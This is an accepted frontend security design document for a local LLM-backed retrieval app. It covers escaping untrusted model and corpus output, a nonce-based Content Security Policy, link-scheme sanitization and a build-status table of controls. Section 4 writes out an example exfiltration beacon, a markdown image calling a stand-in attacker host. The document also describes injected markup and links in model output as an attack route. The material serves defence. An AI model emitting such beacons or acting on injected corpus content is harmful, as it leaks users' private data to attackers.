# Content security — rendering, CSP & exfiltration

**Status**: ACCEPTED (2026-07-26) — flows from ratified [threat-model](threat-model.md) decisions
D1/D4; the mechanisms below are the frontend security design to build against, living.
**Relates to**: [threat-model T2, D1, T7, D4](threat-model.md) · [trust-boundary](trust-boundary.md) ·
[ADR-0015 capability contract](../adr/0015-llm-capability-contract.md)

The **output-side** security contract (the input side — prompt injection — lives in
[threat-model T1](threat-model.md#t1--indirect-prompt-injection-via-the-corpus-high) and `rag.py`).
Two adversarial sources feed the UI — the **retrieved corpus** and the **model's own output** — and
neither may ever become executable code or an exfiltration channel.

## 1. The rule

Both corpus content and model output are **untrusted**. They may become *text on screen* and
nothing else — never markup, never script, never an auto-loaded resource.

## 2. Rendering policy (D1)

- **Escape-at-render (floor).** All untrusted/generated text lands in **text nodes or value
  attributes only**. No `dangerouslySetInnerHTML` for model/corpus content; rely on JSX
  auto-escaping. Free-form output (email drafts, reports) renders into escaped text / editable
  fields — free-form stays free-form, and stays safe.
- **Structured envelope (phased).** The model returns typed output (`{ type, …fields }`); the
  design-system components render the structure; prose lives in text fields. Ollama's `format` +
  JSON schema constrains the model; a **validation/repair loop** re-asks on malformed JSON. Ship
  escape-at-render first (closes XSS even for pure free-form), layer the envelope where it buys UI
  richness.
- **Entity links come from retrieval metadata, not model markup.** We know which serials / cases /
  parts were retrieved; the UI matches those in the prose and makes *them* interactive. A model- or
  corpus-emitted `<a href=…>` never becomes a link — which also closes the "link that targets an
  Admin route" vector ([trust-boundary §5](trust-boundary.md#5-csrf--request-integrity)).
- **If markdown is ever rendered** (fallback, not preferred): a hardened parser (`html: false`) +
  DOMPurify allowlist, applied to **both** model output and snippets. The structured envelope is
  preferred precisely because it deletes this arms race.

## 3. Content Security Policy

Served by the gateway on both surfaces (Report-Only first, then enforce):

```
default-src 'self';
script-src  'self' 'nonce-<per-response>';
style-src   'self' 'nonce-<per-response>';
img-src     'self' data:;
font-src    'self';
connect-src 'self';
object-src  'none';
base-uri    'none';
frame-ancestors 'none';
form-action 'self';
```

- **No inline scripts** (nonce/hash only) → an injected `<script>` cannot run.
- **`connect-src` / `img-src` = `'self'`** → no exfil beacon can reach an attacker host.
- **`font-src 'self'`** → self-host IBM Plex; retires the prototype's CDN font fetch (also a
  design-backlog item) and supports zero-egress.
- `object-src`/`base-uri`/`frame-ancestors 'none'` → no plugins, no base-tag hijack, no clickjacking.

## 4. Links & external resources

- **No auto-loaded external resources** from model/corpus output — a `![](http://attacker/?d=<data>)`
  is both an exfil beacon and a breach of the local-private promise. `img-src 'self'` blocks it;
  strip/relativize such references at render.
- **Sanitize href schemes** — allow `https:`/`mailto:`; block `javascript:` and `data:` for links.
  External links get `rel="noopener noreferrer"`; consider confirm-on-external-navigation.
- The **Copy response** action copies plain text — no active content, safe.

## 5. Exfiltration guards & verifiable zero-egress (T7 / D4)

- Fully local, the one live exfil channel is the renderer fetching external resources — closed by §3
  (`connect-src`/`img-src` `'self'`) + §4 (no auto-load).
- **"Private" is verified at the network layer**, not asserted: no telemetry, no analytics, no CDN,
  no remote fonts/images. Validate with an offline run / network monitor showing zero outbound
  connections during normal use.
- The model is local (Ollama) — no API egress. Any future live Salesforce is Admin-only,
  capability-gated ([ADR-0015](../adr/0015-llm-capability-contract.md)), and zone-gated
  ([threat-model D3](threat-model.md#d3--network-zone-posture)).

## 6. Status

| Control | State |
| :-- | :-- |
| Escape-at-render (no HTML path for untrusted content) | **Built** — Chat renders untrusted text via React text nodes; no `dangerouslySetInnerHTML`. Broader corpus/source surfaces inherit the same rule as they land. |
| Structured envelope + validation/repair | **Partially built** — `patronus_answer` envelope + shared `validateAnswerStructure` on both runtimes; the Ollama path has the repair loop, the worker path fails closed (no repair loop). |
| Entity links from retrieval metadata | **To build** — the UI keys off known entity metadata, not retrieval-backed matching. |
| CSP (nonce, `'self'` connect/img/font) | **Built** — gateway `withSecurityHeaders` serves the nonce CSP (enforced, not Report-Only). |
| Self-host fonts (retire CDN) | **Partially built** — no CDN/remote font fetch (CSP `font-src 'self'` + system-font fallback); IBM Plex woff2 not yet bundled. |
| Href-scheme sanitization, `rel=noopener` | **To build** |
| Verifiable zero-egress audit | **To build** |

## Not in this document

Prompt-injection *input* defense → [threat-model T1](threat-model.md#t1--indirect-prompt-injection-via-the-corpus-high)
and `rag.py`. The Chat/Admin boundary → [trust-boundary](trust-boundary.md). Capability/action detail →
[ADR-0015](../adr/0015-llm-capability-contract.md).
